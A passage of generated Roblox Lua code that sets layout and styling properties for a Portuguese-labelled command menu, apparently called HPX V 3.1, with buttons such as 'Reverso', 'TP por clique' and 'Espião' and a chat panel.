Converted["_Atalho7"].Font = Enum.Font.FredokaOne
Converted["_Atalho7"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho7"].PlaceholderText = "—"
Converted["_Atalho7"].Text = ""
Converted["_Atalho7"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho7"].TextScaled = true
Converted["_Atalho7"].TextWrapped = true
Converted["_Atalho7"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho7"].BorderSizePixel = 0
Converted["_Atalho7"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho7"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho7"].ZIndex = 3
Converted["_Atalho7"].AutoLocalize = false
Converted["_Atalho7"].Name = "Atalho"
Converted["_Atalho7"].Parent = Converted["_CmdCarinho"]

Converted["_UITextSizeConstraint34"].MaxTextSize = 16
Converted["_UITextSizeConstraint34"].Parent = Converted["_Atalho7"]

Converted["_UICorner28"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner28"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner28"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner28"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner28"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner28"].Parent = Converted["_Atalho7"]

Converted["_Favoritar7"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar7"].Text = "?"
Converted["_Favoritar7"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar7"].TextScaled = true
Converted["_Favoritar7"].TextWrapped = true
Converted["_Favoritar7"].BackgroundTransparency = 1
Converted["_Favoritar7"].BorderSizePixel = 0
Converted["_Favoritar7"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar7"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar7"].ZIndex = 4
Converted["_Favoritar7"].AutoLocalize = false
Converted["_Favoritar7"].Name = "Favoritar"
Converted["_Favoritar7"].Parent = Converted["_CmdCarinho"]

Converted["_Limite22"].MaxTextSize = 24
Converted["_Limite22"].Name = "Limite"
Converted["_Limite22"].Parent = Converted["_Favoritar7"]

Converted["_Executar7"].Name = "Executar"
Converted["_Executar7"].Parent = Converted["_CmdCarinho"]

Converted["_UIPadding4"].Parent = Converted["_Comandos"]

Converted["_PlayerSelecionado"].Name = "PlayerSelecionado"
Converted["_PlayerSelecionado"].Parent = Converted["_Comandos"]

Converted["_FlyAtivo"].Name = "FlyAtivo"
Converted["_FlyAtivo"].Parent = Converted["_Comandos"]

Converted["_UICorner29"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner29"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner29"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner29"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner29"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner29"].Parent = Converted["_mainFrame"]

Converted["_UIAspectRatioConstraint"].AspectRatio = 1.355339765548706
Converted["_UIAspectRatioConstraint"].Parent = Converted["_mainFrame"]

Converted["_Versao"].Font = Enum.Font.FredokaOne
Converted["_Versao"].Text = "V 3.1"
Converted["_Versao"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Versao"].TextScaled = true
Converted["_Versao"].TextSize = 14
Converted["_Versao"].TextWrapped = true
Converted["_Versao"].BackgroundColor3 = Color3.fromRGB(0, 0, 255)
Converted["_Versao"].BackgroundTransparency = 1
Converted["_Versao"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Versao"].BorderSizePixel = 0
Converted["_Versao"].Position = UDim2.new(0.88573724, 0, 0.0212615933, 0)
Converted["_Versao"].Size = UDim2.new(0.101262793, 0, 0.0477915443, 0)
Converted["_Versao"].Name = "Versao"
Converted["_Versao"].Parent = Converted["_mainFrame"]

Converted["_ChatFrame"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_ChatFrame"].BackgroundTransparency = 0.800000011920929
Converted["_ChatFrame"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ChatFrame"].BorderSizePixel = 0
Converted["_ChatFrame"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_ChatFrame"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_ChatFrame"].Visible = false
Converted["_ChatFrame"].Name = "ChatFrame"
Converted["_ChatFrame"].Parent = Converted["_mainFrame"]

Converted["_UICorner30"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner30"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner30"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner30"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner30"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner30"].Parent = Converted["_ChatFrame"]

Converted["_UIPadding5"].PaddingBottom = UDim.new(0, 10)
Converted["_UIPadding5"].PaddingLeft = UDim.new(0, 10)
Converted["_UIPadding5"].PaddingRight = UDim.new(0, 10)
Converted["_UIPadding5"].PaddingTop = UDim.new(0, 10)
Converted["_UIPadding5"].Parent = Converted["_ChatFrame"]

Converted["_Chat"].Image = "rbxassetid://86257000006123"
Converted["_Chat"].BackgroundColor3 = Color3.fromRGB(57.00000420212746, 57.00000420212746, 84.00000259280205)
Converted["_Chat"].BackgroundTransparency = 1
Converted["_Chat"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Chat"].BorderSizePixel = 0
Converted["_Chat"].LayoutOrder = 2
Converted["_Chat"].Position = UDim2.new(0.0872131363, 0, -5.06230172e-05, 0)
Converted["_Chat"].Size = UDim2.new(1, 0, 1, 0)
Converted["_Chat"].Name = "Chat"
Converted["_Chat"].Parent = Converted["_ChatFrame"]

Converted["_UICorner31"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner31"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner31"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner31"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner31"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner31"].Parent = Converted["_Chat"]

Converted["_escrita"].Font = Enum.Font.FredokaOne
Converted["_escrita"].PlaceholderColor3 = Color3.fromRGB(182.00000435113907, 185.00000417232513, 193.00000369548798)
Converted["_escrita"].PlaceholderText = "Digite uma mensagem"
Converted["_escrita"].Text = ""
Converted["_escrita"].TextColor3 = Color3.fromRGB(182.00000435113907, 185.00000417232513, 193.00000369548798)
Converted["_escrita"].TextScaled = true
Converted["_escrita"].TextSize = 14
Converted["_escrita"].TextWrapped = true
Converted["_escrita"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_escrita"].BackgroundColor3 = Color3.fromRGB(40.00000141561031, 43.00000123679638, 48.000000938773155)
Converted["_escrita"].BorderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_escrita"].BorderSizePixel = 0
Converted["_escrita"].Position = UDim2.new(0.0205765441, 0, 0.858138919, 0)
Converted["_escrita"].Size = UDim2.new(0.834029019, 0, 0.108060502, 0)
Converted["_escrita"].Name = "escrita"
Converted["_escrita"].Parent = Converted["_Chat"]

Converted["_UICorner32"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner32"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner32"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner32"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner32"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner32"].Parent = Converted["_escrita"]

Converted["_UIPadding6"].PaddingLeft = UDim.new(0.0549999997, 0)
Converted["_UIPadding6"].Parent = Converted["_escrita"]

Converted["_UITextSizeConstraint35"].MaxTextSize = 14
Converted["_UITextSizeConstraint35"].Parent = Converted["_escrita"]

Converted["_Enviar"].AutoButtonColor = false
Converted["_Enviar"].BackgroundColor3 = Color3.fromRGB(0, 170.0000050663948, 0)
Converted["_Enviar"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Enviar"].BorderSizePixel = 0
Converted["_Enviar"].Position = UDim2.new(0.884792089, 0, 0.858138919, 0)
Converted["_Enviar"].Size = UDim2.new(0.0947909877, 0, 0.108060502, 0)
Converted["_Enviar"].Name = "Enviar"
Converted["_Enviar"].Parent = Converted["_Chat"]

Converted["_UICorner33"].BottomLeftRadius = UDim.new(0.200000003, 0)
Converted["_UICorner33"].BottomRightRadius = UDim.new(0.200000003, 0)
Converted["_UICorner33"].CornerRadius = UDim.new(0.200000003, 0)
Converted["_UICorner33"].TopLeftRadius = UDim.new(0.200000003, 0)
Converted["_UICorner33"].TopRightRadius = UDim.new(0.200000003, 0)
Converted["_UICorner33"].Parent = Converted["_Enviar"]

Converted["_ImageLabel1"].Image = "rbxassetid://75253323053409"
Converted["_ImageLabel1"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_ImageLabel1"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_ImageLabel1"].BackgroundTransparency = 1
Converted["_ImageLabel1"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ImageLabel1"].BorderSizePixel = 0
Converted["_ImageLabel1"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_ImageLabel1"].Size = UDim2.new(0.600000024, 0, 0.600000024, 0)
Converted["_ImageLabel1"].Parent = Converted["_Enviar"]

Converted["_UIAspectRatioConstraint1"].AspectRatio = 1.1325212717056274
Converted["_UIAspectRatioConstraint1"].AspectType = Enum.AspectType.ScaleWithParentSize
Converted["_UIAspectRatioConstraint1"].Parent = Converted["_ChatFrame"]

Converted["_UIListLayout1"].Padding = UDim.new(0.00999999978, 0)
Converted["_UIListLayout1"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIListLayout1"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIListLayout1"].Parent = Converted["_ChatFrame"]

Converted["_hpx"].Font = Enum.Font.FredokaOne
Converted["_hpx"].Text = "HPX"
Converted["_hpx"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_hpx"].TextScaled = true
Converted["_hpx"].TextSize = 14
Converted["_hpx"].TextWrapped = true
Converted["_hpx"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_hpx"].BackgroundColor3 = Color3.fromRGB(0, 0, 255)
Converted["_hpx"].BackgroundTransparency = 1
Converted["_hpx"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_hpx"].BorderSizePixel = 0
Converted["_hpx"].Position = UDim2.new(0.0519076809, 0, -8.94501468e-08, 0)
Converted["_hpx"].Size = UDim2.new(0.213489994, 0, 0.167961255, 0)
Converted["_hpx"].Name = "hpx"
Converted["_hpx"].Parent = Converted["_mainFrame"]

Converted["_Movimento"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_Movimento"].BackgroundTransparency = 0.800000011920929
Converted["_Movimento"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Movimento"].BorderSizePixel = 0
Converted["_Movimento"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_Movimento"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_Movimento"].Visible = false
Converted["_Movimento"].ZIndex = 10
Converted["_Movimento"].Name = "Movimento"
Converted["_Movimento"].Parent = Converted["_mainFrame"]

Converted["_UICorner34"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner34"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner34"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner34"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner34"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner34"].Parent = Converted["_Movimento"]

Converted["_Acoes"].AutomaticCanvasSize = Enum.AutomaticSize.Y
Converted["_Acoes"].CanvasSize = UDim2.new(0, 0, 0, 0)
Converted["_Acoes"].ScrollBarImageColor3 = Color3.fromRGB(161.0000056028366, 167.00000524520874, 187.00000405311584)
Converted["_Acoes"].ScrollBarImageTransparency = 0.15000000596046448
Converted["_Acoes"].ScrollBarThickness = 5
Converted["_Acoes"].ScrollingDirection = Enum.ScrollingDirection.Y
Converted["_Acoes"].VerticalScrollBarInset = Enum.ScrollBarInset.Always
Converted["_Acoes"].Active = true
Converted["_Acoes"].BackgroundColor3 = Color3.fromRGB(52.00000450015068, 61.00000396370888, 83.00000265240669)
Converted["_Acoes"].BackgroundTransparency = 1
Converted["_Acoes"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Acoes"].BorderSizePixel = 0
Converted["_Acoes"].LayoutOrder = 1
Converted["_Acoes"].Size = UDim2.new(1, 0, 0.745000005, 0)
Converted["_Acoes"].Name = "Acoes"
Converted["_Acoes"].Parent = Converted["_Movimento"]

Converted["_UIGridLayout4"].CellPadding = UDim2.new(0.0219999999, 0, 0.0280000009, 0)
Converted["_UIGridLayout4"].CellSize = UDim2.new(0.486000001, 0, 0.175600007, 0)
Converted["_UIGridLayout4"].FillDirectionMaxCells = 2
Converted["_UIGridLayout4"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIGridLayout4"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIGridLayout4"].Parent = Converted["_Acoes"]

Converted["_UIPadding7"].Parent = Converted["_Acoes"]

Converted["_CmdReverso"].Font = Enum.Font.FredokaOne
Converted["_CmdReverso"].Text = ""
Converted["_CmdReverso"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdReverso"].TextScaled = true
Converted["_CmdReverso"].TextSize = 25
Converted["_CmdReverso"].TextWrapped = true
Converted["_CmdReverso"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdReverso"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdReverso"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdReverso"].BorderSizePixel = 0
Converted["_CmdReverso"].LayoutOrder = 10
Converted["_CmdReverso"].Size = UDim2.new(0, 200, 0, 50)
Converted["_CmdReverso"].Name = "CmdReverso"
Converted["_CmdReverso"].Parent = Converted["_Acoes"]

Converted["_UICorner35"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner35"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner35"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner35"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner35"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner35"].Parent = Converted["_CmdReverso"]

Converted["_Atalho8"].Font = Enum.Font.FredokaOne
Converted["_Atalho8"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho8"].PlaceholderText = "—"
Converted["_Atalho8"].Text = ""
Converted["_Atalho8"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho8"].TextScaled = true
Converted["_Atalho8"].TextSize = 20
Converted["_Atalho8"].TextWrapped = true
Converted["_Atalho8"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho8"].BorderColor3 = Color3.fromRGB(0, 170.0000050663948, 255)
Converted["_Atalho8"].BorderSizePixel = 0
Converted["_Atalho8"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho8"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho8"].ZIndex = 3
Converted["_Atalho8"].AutoLocalize = false
Converted["_Atalho8"].Name = "Atalho"
Converted["_Atalho8"].Parent = Converted["_CmdReverso"]

Converted["_UITextSizeConstraint36"].MaxTextSize = 16
Converted["_UITextSizeConstraint36"].Parent = Converted["_Atalho8"]

Converted["_UICorner36"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner36"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner36"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner36"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner36"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner36"].Parent = Converted["_Atalho8"]

Converted["_UITextSizeConstraint37"].MaxTextSize = 25
Converted["_UITextSizeConstraint37"].Parent = Converted["_CmdReverso"]

Converted["_UIStroke11"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke11"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke11"].Parent = Converted["_CmdReverso"]

Converted["_Titulo14"].Font = Enum.Font.FredokaOne
Converted["_Titulo14"].Text = "Reverso"
Converted["_Titulo14"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo14"].TextScaled = true
Converted["_Titulo14"].TextSize = 14
Converted["_Titulo14"].TextWrapped = true
Converted["_Titulo14"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo14"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo14"].BackgroundTransparency = 1
Converted["_Titulo14"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo14"].BorderSizePixel = 0
Converted["_Titulo14"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo14"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo14"].AutoLocalize = false
Converted["_Titulo14"].Name = "Titulo"
Converted["_Titulo14"].Parent = Converted["_CmdReverso"]

Converted["_UITextSizeConstraint38"].MaxTextSize = 17
Converted["_UITextSizeConstraint38"].Parent = Converted["_Titulo14"]

Converted["_Favoritar8"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar8"].Text = "?"
Converted["_Favoritar8"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar8"].TextScaled = true
Converted["_Favoritar8"].TextWrapped = true
Converted["_Favoritar8"].BackgroundTransparency = 1
Converted["_Favoritar8"].BorderSizePixel = 0
Converted["_Favoritar8"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar8"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar8"].ZIndex = 4
Converted["_Favoritar8"].AutoLocalize = false
Converted["_Favoritar8"].Name = "Favoritar"
Converted["_Favoritar8"].Parent = Converted["_CmdReverso"]

Converted["_Limite23"].MaxTextSize = 24
Converted["_Limite23"].Name = "Limite"
Converted["_Limite23"].Parent = Converted["_Favoritar8"]

Converted["_Executar8"].Name = "Executar"
Converted["_Executar8"].Parent = Converted["_CmdReverso"]

Converted["_CmdCliqueTP"].Font = Enum.Font.FredokaOne
Converted["_CmdCliqueTP"].Text = ""
Converted["_CmdCliqueTP"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdCliqueTP"].TextScaled = true
Converted["_CmdCliqueTP"].TextSize = 25
Converted["_CmdCliqueTP"].TextWrapped = true
Converted["_CmdCliqueTP"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdCliqueTP"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdCliqueTP"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdCliqueTP"].BorderSizePixel = 0
Converted["_CmdCliqueTP"].LayoutOrder = 7
Converted["_CmdCliqueTP"].Size = UDim2.new(0, 200, 0, 50)
Converted["_CmdCliqueTP"].Name = "CmdCliqueTP"
Converted["_CmdCliqueTP"].Parent = Converted["_Acoes"]

Converted["_UICorner37"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner37"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner37"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner37"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner37"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner37"].Parent = Converted["_CmdCliqueTP"]

Converted["_Atalho9"].Font = Enum.Font.FredokaOne
Converted["_Atalho9"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho9"].PlaceholderText = "—"
Converted["_Atalho9"].Text = ""
Converted["_Atalho9"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho9"].TextScaled = true
Converted["_Atalho9"].TextSize = 20
Converted["_Atalho9"].TextWrapped = true
Converted["_Atalho9"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho9"].BorderColor3 = Color3.fromRGB(0, 170.0000050663948, 255)
Converted["_Atalho9"].BorderSizePixel = 0
Converted["_Atalho9"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho9"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho9"].ZIndex = 3
Converted["_Atalho9"].AutoLocalize = false
Converted["_Atalho9"].Name = "Atalho"
Converted["_Atalho9"].Parent = Converted["_CmdCliqueTP"]

Converted["_UITextSizeConstraint39"].MaxTextSize = 16
Converted["_UITextSizeConstraint39"].Parent = Converted["_Atalho9"]

Converted["_UICorner38"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner38"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner38"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner38"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner38"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner38"].Parent = Converted["_Atalho9"]

Converted["_UITextSizeConstraint40"].MaxTextSize = 25
Converted["_UITextSizeConstraint40"].Parent = Converted["_CmdCliqueTP"]

Converted["_Titulo15"].Font = Enum.Font.FredokaOne
Converted["_Titulo15"].Text = "TP por clique"
Converted["_Titulo15"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo15"].TextScaled = true
Converted["_Titulo15"].TextSize = 14
Converted["_Titulo15"].TextWrapped = true
Converted["_Titulo15"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo15"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo15"].BackgroundTransparency = 1
Converted["_Titulo15"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo15"].BorderSizePixel = 0
Converted["_Titulo15"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo15"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo15"].AutoLocalize = false
Converted["_Titulo15"].Name = "Titulo"
Converted["_Titulo15"].Parent = Converted["_CmdCliqueTP"]

Converted["_UITextSizeConstraint41"].MaxTextSize = 17
Converted["_UITextSizeConstraint41"].Parent = Converted["_Titulo15"]

Converted["_UIStroke12"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke12"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke12"].Parent = Converted["_CmdCliqueTP"]

Converted["_Favoritar9"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar9"].Text = "?"
Converted["_Favoritar9"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar9"].TextScaled = true
Converted["_Favoritar9"].TextWrapped = true
Converted["_Favoritar9"].BackgroundTransparency = 1
Converted["_Favoritar9"].BorderSizePixel = 0
Converted["_Favoritar9"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar9"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar9"].ZIndex = 4
Converted["_Favoritar9"].AutoLocalize = false
Converted["_Favoritar9"].Name = "Favoritar"
Converted["_Favoritar9"].Parent = Converted["_CmdCliqueTP"]

Converted["_Limite24"].MaxTextSize = 24
Converted["_Limite24"].Name = "Limite"
Converted["_Limite24"].Parent = Converted["_Favoritar9"]

Converted["_Executar9"].Name = "Executar"
Converted["_Executar9"].Parent = Converted["_CmdCliqueTP"]

Converted["_CmdEspiao"].Font = Enum.Font.FredokaOne
Converted["_CmdEspiao"].Text = ""
Converted["_CmdEspiao"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdEspiao"].TextScaled = true
Converted["_CmdEspiao"].TextSize = 25
Converted["_CmdEspiao"].TextWrapped = true
Converted["_CmdEspiao"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdEspiao"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdEspiao"].BorderColor3 = Color3.fromRGB(0, 170.0000050663948, 255)
Converted["_CmdEspiao"].BorderSizePixel = 0
Converted["_CmdEspiao"].LayoutOrder = 14
Converted["_CmdEspiao"].Position = UDim2.new(0.0154919364, 0, 0, 0)
Converted["_CmdEspiao"].Size = UDim2.new(0.286853015, 0, 0.114044294, 0)
Converted["_CmdEspiao"].Name = "CmdEspiao"
Converted["_CmdEspiao"].Parent = Converted["_Acoes"]

Converted["_UICorner39"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner39"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner39"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner39"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner39"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner39"].Parent = Converted["_CmdEspiao"]

Converted["_Atalho10"].Font = Enum.Font.FredokaOne
Converted["_Atalho10"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho10"].PlaceholderText = "—"
Converted["_Atalho10"].Text = ""
Converted["_Atalho10"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho10"].TextScaled = true
Converted["_Atalho10"].TextSize = 20
Converted["_Atalho10"].TextWrapped = true
Converted["_Atalho10"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho10"].BorderColor3 = Color3.fromRGB(0, 170.0000050663948, 255)
Converted["_Atalho10"].BorderSizePixel = 0
Converted["_Atalho10"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho10"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho10"].ZIndex = 3
Converted["_Atalho10"].AutoLocalize = false
Converted["_Atalho10"].Name = "Atalho"
Converted["_Atalho10"].Parent = Converted["_CmdEspiao"]

Converted["_UITextSizeConstraint42"].MaxTextSize = 16
Converted["_UITextSizeConstraint42"].Parent = Converted["_Atalho10"]

Converted["_UICorner40"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner40"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner40"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner40"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner40"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner40"].Parent = Converted["_Atalho10"]

Converted["_UITextSizeConstraint43"].MaxTextSize = 25
Converted["_UITextSizeConstraint43"].Parent = Converted["_CmdEspiao"]

Converted["_UIStroke13"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke13"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke13"].Parent = Converted["_CmdEspiao"]

Converted["_Titulo16"].Font = Enum.Font.FredokaOne
Converted["_Titulo16"].Text = "Espião"
Converted["_Titulo16"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo16"].TextScaled = true
Converted["_Titulo16"].TextSize = 14
Converted["_Titulo16"].TextWrapped = true
Converted["_Titulo16"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo16"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo16"].BackgroundTransparency = 1
Converted["_Titulo16"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo16"].BorderSizePixel = 0
Converted["_Titulo16"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo16"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo16"].AutoLocalize = false
Converted["_Titulo16"].Name = "Titulo"
Converted["_Titulo16"].Parent = Converted["_CmdEspiao"]

Converted["_UITextSizeConstraint44"].MaxTextSize = 17
Converted["_UITextSizeConstraint44"].Parent = Converted["_Titulo16"]

Converted["_Favoritar10"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar10"].Text = "?"
Converted["_Favoritar10"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar10"].TextScaled = true
Converted["_Favoritar10"].TextWrapped = true
Converted["_Favoritar10"].BackgroundTransparency = 1
Converted["_Favoritar10"].BorderSizePixel = 0
